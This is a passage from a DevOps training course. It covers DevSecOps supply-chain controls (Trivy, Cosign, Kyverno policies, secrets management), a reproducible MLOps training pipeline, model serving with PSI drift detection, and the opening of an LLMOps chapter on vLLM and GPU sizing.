> **Scanners:** **Trivy `v0.77.0`** (FS + container + IaC + SBOM) | **Checkov** | **CodeQL** | **OWASP ZAP** | **SonarQube `2026.5 LTA` / `2026.6`**  
> **Signing & Secrets:** **Cosign `v3.1.7`** (Sigstore keyless OIDC) | **HashiCorp Vault `v2.2.3`** / **OpenBao `v2.7.4`** (LF OSS fork with PQC ML-DSA/ML-KEM) | **External Secrets Operator `v1`**  
> **Policy as Code:** **Kyverno `v1.20.0`** (CEL-based **`ValidatingPolicy`** — replacing legacy `ClusterPolicy`!)  
> **Companion Project:** `projects/phase-15-devsecops/`

---

## 15.1 Secure SDLC & Shift-Left Security Architecture

Bolt-on security reviews at the end of a sprint slow releases and still miss supply-chain compromises. **DevSecOps** automates layered **preventive, detective, and admission controls** directly into developer workstations, CI pipelines, artifact registries, and Kubernetes API admission.

```mermaid
flowchart TB
    DEV["Developer Workstation (Pre-Commit + Push Protection)"] --> PR["Pull Request (SAST / CodeQL + SCA + Secret Scan + Checkov)"]
    PR --> BUILD["BuildKit Multi-Stage + CycloneDX/SPDX SBOM + Trivy Image"]
    BUILD --> SIGN["Cosign v3.1.7 Keyless OIDC Sign + SLSA Attestation"]
    SIGN --> REG["Amazon ECR / GHCR (Immutable @sha256 Digest)"]
    REG --> ADM["Kyverno v1.20.0 CEL ValidatingPolicy (Verify Signature + PSS)"]
    VLT["Vault v2.2.3 / OpenBao v2.7.4 / AWS Secrets Mgr"] --> ESO["External Secrets Operator (1h Rotation)"]
    ESO --> POD["Hardened Pod (UID 10001, readOnlyRootFS, Zero Static Keys)"]
    ADM --> POD
    POD --> DAST["OWASP ZAP Dynamic Scan (Staging)"]
```

### Complete Security Testing Taxonomy

| Control | What It Catches | When It Runs | NexusFlow Tooling |
| :--- | :--- | :--- | :--- |
| **Secret Scanning** | Hardcoded API keys, AWS tokens, private PEMs | Pre-commit, Push Protection, CI | GitHub Push Protection + Gitleaks |
| **SAST** | SQLi, command injection, SSRF, unsafe deserialization in *your* code | Every PR | CodeQL (`codeql-action@v4`), SonarQube |
| **SCA** | Known CVEs & license issues in *transitive* deps | Every PR + nightly | **Trivy `v0.77.0` `fs`**, Dependabot |
| **IaC Scanning** | Public S3, unencrypted RDS, `0.0.0.0/0` SSH, root containers | Every PR | **Trivy `config`**, **Checkov** |
| **Container Scanning** | Base-image OpenSSL/glibc/musl CVEs | Build + scheduled registry re-scan | **Trivy `image`** (`--ignore-unfixed`) |
| **DAST** | Live auth bypass, XSS, CSRF, broken headers on running staging app | Post-deploy staging | **OWASP ZAP** baseline/API scan |
| **Policy as Code** | `:latest` tags, privileged pods, unsigned images | Cluster admission | **Kyverno `v1.20.0` CEL `ValidatingPolicy`** |

## 15.2 Software Supply-Chain Security: SBOM, Cosign & Kyverno CEL

1. **SBOM (Software Bill of Materials):** Generate **CycloneDX** (`sbom.cdx.json`) or **SPDX** JSON on every build so when the next Log4Shell-scale zero-day hits, security answers *"which running services include library X?"* in seconds via inventory search instead of emergency container spelunking!
2. **Keyless Signing (`Cosign v3.1.7`):** Eliminates long-lived GPG/signing private keys! GitHub Actions exchanges its OIDC JWT for a short-lived **Fulcio** certificate logged immutably to **Rekor**, binding the image digest (`@sha256:...`) to the exact repo, commit SHA, and workflow file.
3. **Kyverno `v1.20.0` Shift (`ValidatingPolicy`):** Legacy Kyverno `ClusterPolicy` APIs are superseded by Kubernetes-native **CEL (Common Expression Language)** **`ValidatingPolicy`** (`policies.kyverno.io/v1`) — evaluated in-process with dramatically faster admission latency and cleaner audit ergonomics!

## 15.3 Secrets Management: Vault `v2.2.3`, OpenBao `v2.7.4` & ESO

- **Vault vs. OpenBao vs. AWS Secrets Manager:**

| Engine | License / Model | Best Fit |
| :--- | :--- | :--- |
| **AWS Secrets Manager** | Managed SaaS (per secret + API call) | AWS-first orgs wanting automatic RDS rotation with zero ops |
| **HashiCorp Vault `v2.2.3`** | Enterprise / BSL | Dynamic short-lived DB/SSH/PKI leases across multi-cloud |
| **OpenBao `v2.7.4`** | **Linux Foundation OSS fork** (MPL-2.0, PQC ML-DSA/ML-KEM) | Teams avoiding BSL licensing while keeping full Vault-compatible APIs |

- **External Secrets Operator (ESO):** Syncs encrypted secrets from Vault/OpenBao/AWS Secrets Manager into Kubernetes `Secret` objects on a `refreshInterval` (e.g., `1h`), keeping Git completely free of credentials! Always enable **KMS envelope encryption on `etcd`** and **Audit Mode first** before switching new Kyverno policies to `Deny`!

## 15.4 DevSecOps Troubleshooting & Incident Playbook

| Symptom | Root Cause | Diagnostic / Recovery |
| :--- | :--- | :--- |
| **Deploy blocked by Kyverno `Deny`** | `:latest` tag, root UID, or unsigned digest | Inspect `kubectl get events -n <ns>` for exact CEL message; fix manifest/sign |
| **False-positive CI block on unfixed CVE** | Upstream distro has no patch yet | Use `--ignore-unfixed` temporarily + tracked expiry exception file (never permanent ignore!) |
| **`ExternalSecret` stuck `SecretSyncedError`** | Pod Identity / Vault role missing path permission | `kubectl describe externalsecret <name>` — verify IAM/Vault policy path |
| **Secret accidentally committed to Git** | Bypassed local hook | **ROTATE/REVOKE SECRET IMMEDIATELY** (history rewrite alone is NOT enough — assume leaked!) |
| **ZAP scan fails on auth routes** | Missing OpenAPI spec or bearer test token | Pass read-only staging synthetic user JWT; never run destructive ZAP rules against prod |

---

<!-- SOURCE: chapters/phase_15_devsecops/02_project_exercises_interviews.md -->

# Phase 15 (Part 2) — Project 15, Exercises & Interview Prep

## 15.5 Industry Project 15: End-to-End DevSecOps Gate (`projects/phase-15-devsecops/`)

```text
projects/phase-15-devsecops/
├── external-secrets/order-service-secret.yaml       # ESO v1 ExternalSecret sync
├── policies/require-nonroot-and-no-latest.yaml      # Kyverno v1.20.0 CEL ValidatingPolicy
├── workflows/devsecops-gate.yml                     # Gitleaks + Trivy 0.77 + SBOM + Checkov + Cosign 3.1
├── scripts/validate_devsecops.py                    # Offline static checker
└── tests/test_devsecops.py                          # Automated unit tests
```

### Kyverno `v1.20.0` CEL Policy (`policies/require-nonroot-and-no-latest.yaml`)

```yaml
apiVersion: policies.kyverno.io/v1
kind: ValidatingPolicy
metadata:
  name: require-nonroot-and-no-latest
spec:
  validationActions: [Deny]
  matchConstraints:
    resourceRules:
      - apiGroups: [""]
        apiVersions: ["v1"]
        operations: ["CREATE", "UPDATE"]
        resources: ["pods"]
  validations:
    - expression: "object.spec.containers.all(c, !c.image.endsWith(':latest'))"
      message: "Mutable ':latest' image tags are forbidden — pin an immutable version or @sha256 digest."
    - expression: "has(object.spec.securityContext) && object.spec.securityContext.runAsNonRoot == true"
      message: "Pods must enforce spec.securityContext.runAsNonRoot: true."
```

### External Secrets Operator (`external-secrets/order-service-secret.yaml`)

```yaml
apiVersion: external-secrets.io/v1
kind: ExternalSecret
metadata:
  name: order-service-db-creds
  namespace: nexus-prod
spec:
  refreshInterval: 1h
  secretStoreRef: { name: aws-secretsmanager-store, kind: ClusterSecretStore }
  target: { name: order-service-db, creationPolicy: Owner }
  data:
    - secretKey: DATABASE_URL
      remoteRef: { key: nexusflow/prod/order-service, property: database_url }
```

### Run Offline Validation

```bash
python projects/phase-15-devsecops/scripts/validate_devsecops.py
python -m unittest discover -s projects/phase-15-devsecops/tests -v
```

> [!NOTE]
> `workflows/devsecops-gate.yml` echoes the exact `gitleaks`, `trivy`, `checkov`, and `cosign` CLI invocations safely for offline teaching repos — remove `echo` wrappers in your live CI repo with real images/digests and OIDC permissions.

## 15.6 Exercises (Section H)
- **Beginner:** (1) Run `trivy fs .` and inspect HIGH/CRITICAL findings; (2) generate a CycloneDX SBOM (`sbom.cdx.json`) for Project 09; (3) explain why rewriting Git history never fixes a leaked key.
- **Intermediate:** (4) Test `require-nonroot-and-no-latest.yaml` in `Audit` mode against a `:latest` root pod; (5) wire ESO to LocalStack/OpenBao dev mode; (6) run Checkov against Phase 10/11 Terraform files.
- **Advanced:** (7) Configure keyless **Cosign `v3.1.7`** image verification inside Kyverno `ValidatingPolicy` (reject unsigned images!); (8) design a **secret-rotation runbook** covering DB password + KMS + JWT signing key zero-downtime rollover.

## 15.7 Interview Preparation (Section I)
1. **SAST vs. SCA vs. DAST?** SAST analyzes *your* source code statically; SCA scans *third-party/transitive* packages for known CVEs & licenses; DAST probes the *live running* staging application dynamically over HTTP.
2. **Why Cosign keyless signing over static GPG keys?** Eliminates key-storage/rotation liability by binding short-lived Fulcio certs + GitHub OIDC identity into an auditable Rekor transparency log.
3. **Why is `:latest` banned in production?** Mutable tags break reproducibility, hide which code runs across pods, and defeat rollback/SBOM audit trails. Always pin `@sha256:...` digests!
4. **Why OpenBao `v2.7.4` vs. HashiCorp Vault `v2.2.3`?** OpenBao provides an MPL-2.0 Linux Foundation open-source drop-in compatible with Vault APIs (adding PQC ML-DSA/ML-KEM) for teams avoiding BSL licensing.
5. **What is the safest rollout sequence for a new Kyverno `Deny` policy?** Deploy in **`Audit`** mode first → inspect policy reports across all namespaces for 1–2 weeks → fix offending workloads → switch to **`Deny`** on new namespaces/deploys without causing an unplanned outage!

---

<!-- SOURCE: chapters/phase_15_devsecops/03_phase15_summary_and_references.md -->

# Phase 15 Summary, Checkpoints, and Next Steps

- **All 22 of 22 topics completed:** Secure SDLC, SAST/DAST/SCA, **SonarQube**, **Trivy `v0.77.0`**, **OWASP ZAP**, **Checkov**, **Vault `v2.2.3` / OpenBao `v2.7.4`**, **ESO `v1`**, **CycloneDX/SPDX SBOM**, **Cosign `v3.1.7`**, **Kyverno `v1.20.0` CEL `ValidatingPolicy`**, IAM least privilege, and supply-chain security.
- **Project 15:** `projects/phase-15-devsecops/` — offline validator + unit test suite passing.
- **Next:** Proceed to **Phase 16 — MLOps Fundamentals and Machine Learning Infrastructure** to bridge software DevOps into reproducible ML pipelines with **DVC**, **MLflow**, and **Airflow**.

---

<!-- SOURCE: chapters/phase_16_mlops/01_part1_mlops_dvc_mlflow_airflow.md -->

# Phase 16 — MLOps Fundamentals and Machine Learning Infrastructure

> **Verified Phase 16 Baseline (December 2026):**  
> **Experiment Tracking & Registry:** **MLflow `v3.18.2`** (`@champion` / `@challenger` aliases — legacy `Staging`/`Production` stages deprecated!)  
> **Orchestration & Data:** **Apache Airflow `v3.4.1`** (`airflow.sdk` Task SDK!) | **DVC `v3.67.1`** | **Kubeflow** (K8s-native alternative)  
> **ML Frameworks:** **PyTorch `v2.16.0`** | **scikit-learn `v1.10.0`** | **Python `3.14`/`3.13` + `uv`**  
> **Companion Project:** `projects/phase-16-mlops-training/`

---

## 16.1 Why Classical DevOps Isn't Enough for ML Systems

Traditional software behavior equals **`Code + Config`**. Machine learning behavior equals **`Code + Data + Hyperparameters + Random Seed + Environment`**. That creates four failure modes standard CI/CD misses:

1. **Silent Data Drift:** A code deployment didn't change, yet shifting customer behavior degrades revenue/fraud recall quietly!
2. **Data Leakage:** Computing feature scaling (`mean`/`std`) across the *entire* dataset before splitting inflates offline F1 while crashing in production!
3. **Training-Serving Skew:** Computing a feature slightly differently in SQL/Spark offline vs. Java/FastAPI online ruins accuracy silently.
4. **Unreproducible Models:** Overwriting `model.pkl` on S3 with no dataset SHA-256 hash or seed makes regulatory audits and rollbacks impossible.

```mermaid
flowchart TB
    RAW[("Raw Data (S3 / Warehouse)")] --> DVC["DVC v3.67.1 (Git Pointer Hash -> S3 Blob)"]
    DVC --> DAG["Airflow v3.4.1 / Kubeflow Training DAG"]
    DAG --> FEAT["Feature Engineering (Train-Only Scaler, No Leakage!)"]
    FEAT --> TRN["Training (PyTorch v2.16 / scikit-learn v1.10, Fixed Seed)"]
    TRN --> EVAL["Evaluation Gate (F1 >= 0.80, Slice Fairness, Baseline Diff)"]
    EVAL --> MLF["MLflow v3.18.2 Registry (@challenger -> @champion)"]
    MLF -- "Approved Artifact + SHA-256" --> SRV["Phase 17 Model Serving"]
```

## 16.2 Core MLOps Stack: DVC, MLflow, Airflow & Kubeflow

- **Python Environments (`uv` + Lockfiles):** Never run `pip install torch scikit-learn` unpinned in notebooks! Lock exact wheel hashes (`uv.lock` / `pyproject.toml`) and use **Debian Slim / CUDA** bases (never Alpine `musl` for C-extension ML wheels!).
- **Data Versioning (`DVC v3.67.1`):** Git chokes on 10 GB Parquet files. DVC stores tiny `.dvc` pointer JSON/YAML hashes in Git while pushing large datasets to **S3** (`dvc.yaml` defines reproducible stages + `params.yaml` hyperparameters).
- **Experiment Tracking & Registry (`MLflow v3.18.2`):** Logs params, metrics, artifacts, dataset fingerprints, and lineage. **Use model aliases (`@champion`, `@challenger`, `@archived`)** instead of removed/deprecated stage labels!
- **Feature Engineering & Reproducibility:** Always fit imputers/encoders/scalers **strictly on the training split** (`fit_scaler(x_train)`), save scaler parameters inside the model artifact itself (prevents training-serving skew!), and pin random seeds across Python/NumPy/PyTorch.
- **Hyperparameter Tuning:** Use Bayesian/early-stopping search (**Optuna** / Ray Tune) instead of brute-force grid search to avoid burning GPU hours on dead configurations.

### Airflow `v3.4.1` vs. Kubeflow Pipelines

| Criteria | **Apache Airflow `v3.4.1`** | **Kubeflow Pipelines** |
| :--- | :--- | :--- |
| **Core Strength** | Mature SQL/ETL/Spark + ML scheduling (`airflow.sdk` Task SDK) | Native per-step Kubernetes pods with GPU quotas & isolation |
| **Ops Footprint** | Scheduler + API Server + Workers + Metadata DB | Full K8s platform (Istio/Argo Workflows dependencies) |
| **Best Fit** | Teams already running data warehouses & batch ETL | Heavy multi-tenant GPU deep-learning platforms on EKS |

## 16.3 Production MLOps Troubleshooting & Failure Modes

| Symptom | Root Cause | Diagnostic Check | Fix |
| :--- | :--- | :--- | :--- |
| **Offline F1 `0.99`, Prod F1 `0.61`** | **Data leakage** (scaler/target leaked across split) or time-split error | Audit split order (time-based vs random!) & scaler fit | Fit transforms *strictly* on `x_train`; save inside pipeline bundle |
| **Cannot reproduce last month's model** | Missing dataset hash, unpinned wheels, or unseeded RNG | Diff `model_registry.json` / MLflow `dataset_sha256` + `uv.lock` | Track data with DVC + log seed/commit/lockfile hash in MLflow |
| **Airflow DAG hangs / OOMs worker** | Training giant model directly inside scheduler/tiny Python worker | Inspect Airflow task logs & memory cgroup | Offload heavy GPU training to EKS `KubernetesPodOperator` / Ray |
| **Broken model after dependency bump** | Pickling class instances across incompatible `scikit-learn` versions | Deserialize inside CI smoke test | Prefer ONNX/Safetensors or pin exact serving == training versions |

---

<!-- SOURCE: chapters/phase_16_mlops/02_project_exercises_interviews.md -->

# Phase 16 (Part 2) — Project 16, Exercises & Interview Prep

## 16.3 Industry Project 16: Reproducible Churn Training Pipeline (`projects/phase-16-mlops-training/`)

```text
projects/phase-16-mlops-training/
├── dags/nexus_churn_dag.py         # Airflow v3.4.1 Task SDK DAG
├── dvc.yaml                        # Reproducible DVC pipeline definition
├── params.yaml                     # Hyperparameters & min_f1 promotion gate
├── pyproject.toml                  # Dependency specification
├── src/train_pipeline.py           # Zero-dep logistic regression + SHA-256 + F1 gate
└── tests/test_mlops.py             # Reproducibility + gate-rejection unit tests
```

### Key Pipeline Guarantees (`src/train_pipeline.py`)

```python
def fit_scaler(x_train: list[list[float]]) -> tuple[list[float], list[float]]:
    """Fit mean/std strictly on training split (NO test-set data leakage!)."""
    cols = len(x_train[0])
    means = [sum(r[j] for r in x_train) / len(x_train) for j in range(cols)]
    stds = [
        math.sqrt(sum((r[j] - means[j]) ** 2 for r in x_train) / len(x_train)) or 1.0
        for j in range(cols)
    ]
    return means, stds

def run_pipeline(out_dir: Path, *, seed: int = 42, lr: float = 0.15, epochs: int = 200, min_f1: float = 0.80):
    rows = generate_dataset(seed=seed)
    data_hash = dataset_sha256(rows)
    split = int(len(rows) * 0.8)
    train_rows, test_rows = rows[:split], rows[split:]
    means, stds = fit_scaler([r[0] for r in train_rows])
    w, b = train_logreg(scale([r[0] for r in train_rows], means, stds), [r[1] for r in train_rows], lr=lr, epochs=epochs)
    metrics = evaluate(scale([r[0] for r in test_rows], means, stds), [r[1] for r in test_rows], w, b)
    promoted = metrics.f1 >= min_f1
    # Saves scaler + weights + bias + dataset_sha256 + alias ('champion' / 'rejected')
```

### Run & Verify Locally

```bash
python projects/phase-16-mlops-training/src/train_pipeline.py --out-dir /tmp/ml-smoke
python -m unittest discover -s projects/phase-16-mlops-training/tests -v
```

- **Smoke run verified:** Fixed seed `42` yields deterministic `dataset_sha256="a885d3d4d5e0d7be"`, `f1=0.9444`, promoting `alias="champion"` at `min_f1=0.80` and **rejecting** promotion when `min_f1=0.9999`.

## 16.4 Exercises (Section H)
- **Beginner:** (1) Run `train_pipeline.py` twice with `--seed 42` and verify identical `dataset_sha256` & `f1`; (2) lower `min_f1` vs raise `min_f1=0.9999` and observe exit code `2`.
- **Intermediate:** (3) Break the scaler intentionally by fitting on `rows` (train+test) to observe data leakage risk; (4) inspect `dags/nexus_churn_dag.py` (`airflow.sdk`).
- **Advanced:** (5) Swap local JSON registry writes for a real **MLflow `v3.18.2`** tracking server backed by PostgreSQL + S3; (6) configure **DVC `v3.67.1`** S3 remote with IAM OIDC credentials.

## 16.5 Interview Preparation (Section I)
1. **What is training-serving skew?** Accuracy loss when offline training features differ subtly from online serving features (e.g., different null imputation, timezone handling, or scaling). Fix by packaging transforms inside the model artifact or using a shared feature store!
2. **Why store DVC hashes in Git instead of committing `.csv`/`.parquet` blobs?** Git stores full diffs forever in `.git/objects` — large binaries bloat clones to gigabytes and break CI. DVC tracks lightweight SHA-256 pointers while storing blobs in S3.
3. **Why did MLflow replace `Staging`/`Production` stages with aliases?** Fixed stages forced a 1-model-per-stage bottleneck; aliases (`@champion`, `@challenger`, `@canary`) allow arbitrary flexible deployment workflows and clean rollback pointers.
4. **How do you split time-series/fraud datasets safely?** Always split **chronologically** (train on past, test on future) — random K-fold leaks future trends into the past!
5. **When choose Kubeflow over Airflow `v3.4`?** Choose Kubeflow when most workloads are multi-tenant containerized GPU deep-learning jobs on EKS; choose Airflow when orchestrating SQL/ETL warehouses, Python scripts, and hybrid batch jobs together.

---

<!-- SOURCE: chapters/phase_16_mlops/03_phase16_summary_and_references.md -->

# Phase 16 Summary, Checkpoints, and Next Steps

- **All 20 of 20 topics completed:** MLOps lifecycle, `uv` reproducible envs, **DVC `v3.67.1`**, **MLflow `v3.18.2`** (`@champion`/`@challenger`), leakage-free feature scaling, evaluation gates, **Airflow `v3.4.1`** Task SDK vs **Kubeflow**, PyTorch `v2.16` / scikit-learn `v1.10`, and troubleshooting.
- **Project 16:** `projects/phase-16-mlops-training/` — `test_mlops.py` passing (`f1=0.9444`, `alias="champion"`).
- **Next:** Proceed to **Phase 17 — ML Model Serving, Inference and Monitoring** to deploy the `@champion` artifact behind **FastAPI**, Prometheus drift metrics (**PSI**), and automated retraining hooks.

---

<!-- SOURCE: chapters/phase_17_ml_serving/01_part1_serving_drift_monitoring.md -->

# Phase 17 — ML Model Serving, Inference and Monitoring

> **Verified Phase 17 Baseline (December 2026):**  
> **Serving Platforms:** **FastAPI `0.168.x`** | **KServe `v0.17`** (`LLMInferenceService` + KV-cache-aware routing) | **BentoML** | **NVIDIA Triton** / Ray Serve  
> **Deprecated Notice:** **TorchServe was ARCHIVED on August 7, 2025** — do NOT deploy it on new production workloads!  
> **Monitoring & Drift:** **Evidently AI** | **Prometheus `v3.17.0`** (`PSI`, p95/p99 latency, prediction distribution)  
> **Companion Project:** `projects/phase-17-ml-serving/`

---

## 17.1 Model Serialization & Serving Architecture

Moving a model from a Jupyter notebook to `99.9%` production traffic requires treating serialization format, batching, latency SLA, and drift detection as first-class architecture choices.

| Serialization Format | Security | Cross-Language Portability | Best Fit |
| :--- | :--- | :--- | :--- |
| **JSON Weights / Params** | **Highest** (no arbitrary code exec) | Any language (Java/Go/JS/Python) | Linear/logistic models, lightweight trees |
| **ONNX** | High (graph spec) | C++/Java/Rust/Python/GPU TensorRT | Production CV, tabular XGBoost/LightGBM, low-latency CPU/GPU |
| **Safetensors** | High (zero-copy memory-mapped) | PyTorch/HF/vLLM ecosystem | LLMs & deep-learning checkpoints |
| **`pickle` / `joblib`** | **Unsafe for untrusted files!** (RCE on load) | Python-version brittle | Internal trusted cache *only* — never load user-uploaded pickles! |

```mermaid
flowchart TB
    CLIENT["Spring Boot Order API / Web Clients"] --> GW["Gateway API (TLS 1.3)"]
    GW --> API["FastAPI / KServe v0.17 Inference Service (Champion + Shadow Challenger)"]
    MLF[("MLflow v3.18.2 (@champion) + S3")] --> API
    API --> PROM["Prometheus /metrics (RPS, p99, Predictions, PSI Drift)"]
    API --> LOG["Async Feature/Prediction Log -> Kafka / S3"]
    LOG --> EV["Evidently AI / Batch Drift Evaluator (PSI / KS Test)"]
    EV -- "PSI >= 0.25" --> TRN["Airflow v3.4.1 Retrain DAG (Phase 16)"]
```

## 17.2 Real-Time vs. Batch vs. GPU Serving & Framework Selection

- **Real-Time API (FastAPI / KServe):** Synchronous `< 50–150 ms` p95 scoring (fraud check during checkout, churn banner). Use **dynamic batching** on GPU models (`Triton`/`KServe`) so concurrent requests fill matrix-multiply cores instead of running batch size `1`!
- **Batch Inference (Airflow / Spark / K8s `Job`):** Scoring 10M accounts nightly at `02:00` — dramatically cheaper on Spot nodes with zero tail-latency SLA!
- **Serving Framework Selection:**

| Framework | Strengths | Status (Dec 2026) |
| :--- | :--- | :--- |
| **FastAPI `0.168.x`** | Minimal, async, Pydantic validation, great for tabular/micro-models | Active standard |
| **BentoML** | Clean Python packaging, adaptive batching, easy container export | Active |
| **KServe `v0.17`** | CNCF K8s standard, canary traffic split, `LLMInferenceService` CRD | Active |
| **NVIDIA Triton / Ray Serve** | High-throughput multi-framework GPU serving & pipelines | Active |
| **TorchServe** | Legacy PyTorch server | **ARCHIVED Aug 7, 2025 — migrate off!** |

## 17.3 Monitoring, Data Drift vs. Concept Drift & Automated Retraining

- **Data Drift (`P(X)` shifts):** Input feature distributions move (e.g., sudden spike in support tickets after a bad release). Detectable **without waiting for ground-truth labels** via **PSI (Population Stability Index)** or KS test!
  - `PSI < 0.10`: **STABLE**
  - `0.10 <= PSI < 0.25`: **DRIFT_WARN** (alert ML team; investigate upstream schema/bug first!)
  - `PSI >= 0.25`: **DRIFT_CRITICAL** (auto-trigger Airflow retrain DAG + human review!)
- **Concept Drift (`P(Y|X)` shifts):** Same input features now map to a different outcome (e.g., economic shift changes fraud patterns). Requires **delayed ground-truth labels** joined back to logged `prediction_id`s to track rolling precision/recall/AUC!
- **Shadow Deployments & Rollback:** Always deploy `@challenger` in **shadow mode** (mirror live traffic, log predictions, discard response) before canary shifting real user decisions!

## 17.4 ML Serving Troubleshooting Playbook

| Symptom | Root Cause | Diagnostic Check | Fix |
| :--- | :--- | :--- | :--- |
| **High p99, low CPU (`< 30%`)** | Blocking sync inference inside `async def` FastAPI event loop | Measure event-loop lag + worker count | Use `def` endpoint (threadpool), process workers, or Triton |
| **Sudden `PSI = 0.85` spike** | Upstream unit bug (e.g., dollars → cents!) or null-fill shift | Inspect raw feature histograms vs training baseline | Fix data pipeline bug **before** blindly retraining on garbage! |
| **OOM on pod startup** | Loading model twice per Gunicorn/Uvicorn worker | Check `workers × model_ram` vs cgroup limit | Preload model (`--preload`) or share GPU server behind thin API |
| **Slow cold-start autoscaling** | Pulling 8 GB model weights from S3 on every scale-up | Measure pod startup probe duration | Keep 1 warm replica + local NVMe cache / model PVC |

---

<!-- SOURCE: chapters/phase_17_ml_serving/02_project_exercises_interviews.md -->

# Phase 17 (Part 2) — Project 17, Exercises & Interview Prep

## 17.5 Industry Project 17: Live ML Inference & PSI Drift API (`projects/phase-17-ml-serving/`)

```text
projects/phase-17-ml-serving/
├── src/serving.py          # Zero-dep HTTP server (/predict, /healthz, /metrics) + PSI detector
├── src/fastapi_app.py      # Production FastAPI 0.168.x wrapper (syntax-verified via py_compile)
└── tests/test_ml_serving.py # Trains P16 model -> serves /predict -> verifies /metrics & PSI drift
```

### Core Drift Math (`src/serving.py`)

```python
def compute_psi(expected: list[float], actual: list[float], bins: int = 10) -> float:
    """Population Stability Index (PSI): <0.10 stable | 0.10-0.25 warn | >=0.25 drift/retrain."""
    if not expected or not actual:
        return 0.0
    lo, hi = min(min(expected), min(actual)), max(max(expected), max(actual))
    if hi <= lo:
        return 0.0
    step, eps = (hi - lo) / bins, 1e-4

    def hist_props(vals: list[float]) -> list[float]:
        counts = [0] * bins
        for v in vals:
            counts[min(bins - 1, max(0, int((v - lo) / step)))] += 1
        return [max(eps, c / len(vals)) for c in counts]

    e_p, a_p = hist_props(expected), hist_props(actual)
    return round(sum((a - e) * math.log(a / e) for e, a in zip(e_p, a_p)), 4)
```

### Run & Verify Locally

```bash
python -m unittest discover -s projects/phase-17-ml-serving/tests -v
python -m py_compile projects/phase-17-ml-serving/src/fastapi_app.py
```

- **Verified offline:** `test_ml_serving.py` trains Phase 16's real `@champion` artifact, serves live HTTP `POST /predict` & `GET /metrics` (Prometheus exposition format), and proves `compute_psi()` flips `STABLE → DRIFT_CRITICAL` (`should_retrain=True`).

## 17.6 Exercises (Section H)
- **Beginner:** (1) Run `test_ml_serving.py` and inspect sample `/metrics` output; (2) explain why Phase 17 loads JSON weights instead of `pickle`.
- **Intermediate:** (3) Add a `/predict/batch` endpoint scoring 100 rows in one request; (4) test `compute_psi()` with mild shift (`0.10–0.25`) vs severe shift (`>= 0.25`).
- **Advanced:** (5) Wrap `fastapi_app.py` in a non-root Debian Slim Dockerfile with KServe `v0.17` `InferenceService` canary split (`90/10`) and Evidently AI daily report job.

## 17.7 Interview Preparation (Section I)
1. **Why avoid `pickle` for untrusted model artifacts?** Python `pickle` executes arbitrary code during `pickle.load()` via `__reduce__`. Prefer **Safetensors**, **ONNX**, or JSON parameter exports.
2. **Data drift vs. concept drift?** Data drift changes input distribution `P(X)` (catchable immediately with PSI/KS); concept drift changes target relationship `P(Y|X)` (requires delayed ground-truth labels!).
3. **Should every `PSI >= 0.25` alert immediately auto-retrain in production?** **No!** First verify upstream schema/data quality (a unit conversion bug triggers massive PSI and poisoning a retrained model causes outage!). Trigger a candidate DAG run for human/shadow evaluation, never blind auto-promote!
4. **Why is TorchServe avoided on new builds?** PyTorch archived **TorchServe on August 7, 2025** — migrate to **KServe `v0.17`**, **Triton**, **BentoML**, or **Ray Serve**.
5. **FastAPI `async def` vs `def` for CPU-bound inference?** A blocking CPU model inside `async def` freezes the entire Uvicorn event loop for all concurrent requests! Use plain `def` (runs in threadpool) or offload to a dedicated model-serving process.

---

<!-- SOURCE: chapters/phase_17_ml_serving/03_phase17_summary_and_references.md -->

# Phase 17 Summary, Checkpoints, and Next Steps

- **All 20 of 20 topics completed:** Serialization (`ONNX`/`Safetensors`/JSON vs `pickle`), **FastAPI `0.168.x`**, **KServe `v0.17`**, **BentoML**, **TorchServe archive notice (Aug 2025)**, real-time vs batch vs GPU serving, **PSI data drift** vs concept drift, **Evidently AI**, Prometheus `/metrics`, and automated retraining hooks.
- **Project 17:** `projects/phase-17-ml-serving/` — `test_ml_serving.py` passing end-to-end against Phase 16's live model.
- **Next:** Proceed to **Phase 18 — LLMOps and Generative AI Infrastructure** to size GPUs, deploy **`vLLM v0.35.0`**, and enforce **LiteLLM** TPM/USD budget controls.

---

<!-- SOURCE: chapters/phase_18_llmops/01_part1_llmops_vllm_gpu_finops.md -->

# Phase 18 — LLMOps and Generative AI Infrastructure

> **Verified Phase 18 Baseline (December 2026):**  
> **Serving Engines:** **`vLLM v0.35.0`** (PagedAttention + continuous batching) | **Ollama `v0.40.25`** (local dev) | **Hugging Face**  
> **AI Gateway:** **LiteLLM `v1.108.35 LTS` / `v1.114.2`** *(patched Dec 2026 security fixes — never deploy unpatched older minors!)*  
> **Companion Project:** `projects/phase-18-llmops-gateway/`

---

## 18.1 LLM Inference Internals: Prefill, Decode, KV Cache & PagedAttention

Large Language Model serving behaves completely differently from classic ML or REST APIs because autoregressive generation runs in **two distinct hardware-bound phases**:

1. **Prefill Phase (`TTFT` — Time To First Token):** Processes the entire prompt in parallel → **GPU compute-bound (FLOPs)**. Giant RAG contexts inflate TTFT directly!
2. **Decode Phase (`TPOT` — Time Per Output Token):** Generates tokens one-by-one reading *every* weight + KV cache from HBM every step → **GPU memory-bandwidth-bound**!

- **KV Cache:** Caches attention Key/Value tensors for prompt & prior generated tokens so decode avoids recomputing `O(n²)` attention—but grows linearly with `batch × context_len × layers`!
- **PagedAttention (`vLLM v0.35.0`):** Borrows OS virtual-memory paging to allocate non-contiguous KV-cache blocks on demand—cutting VRAM fragmentation waste from `~60–80%` down to `< 4%` and unlocking **continuous (iteration-level) batching** (new requests join mid-generation instead of waiting for the slowest request in a static batch!).

```mermaid
flowchart TB
    APP["Web / FastAPI / Agent Clients"] --> GW["LiteLLM v1.108.35 LTS Gateway (Auth, TPM Limit, Routing, Fallback, Cost)"]
    GW -- "Simple / Low-Cost" --> VL["vLLM v0.35.0 (Self-Hosted GPU Pool, FP8, PagedAttention)"]
    GW -- "Medium" --> MID["Hosted Balanced Model API"]
    GW -- "Complex / >32k ctx" --> FR["Hosted Frontier Model API"]
    GW --> PROM["Prometheus /metrics (TPM, TTFT, TPOT, USD/Tenant, 429s)"]
    VL --> DCGM["NVIDIA DCGM Exporter (GPU Util %, VRAM, Temp)"]
```

## 18.2 GPU VRAM Sizing, Quantization & Hosted vs. Self-Hosted

**Back-of-the-Envelope VRAM Formula:**

$$\text{VRAM (GiB)} \approx \left(\text{Params (B)} \times \text{Bytes/Param} + \text{KV Cache (GiB)}\right) \times 1.20$$

| Precision / Quant | Bytes / Param | Weights Only (`8B`) | Weights Only (`70B`) | Quality / Speed Trade-Off |
| :--- | :---: | :---: | :---: | :--- |
| **`BF16` / `FP16`** | `2.0 B` | `~16 GB` | `~140 GB` | Reference baseline precision |
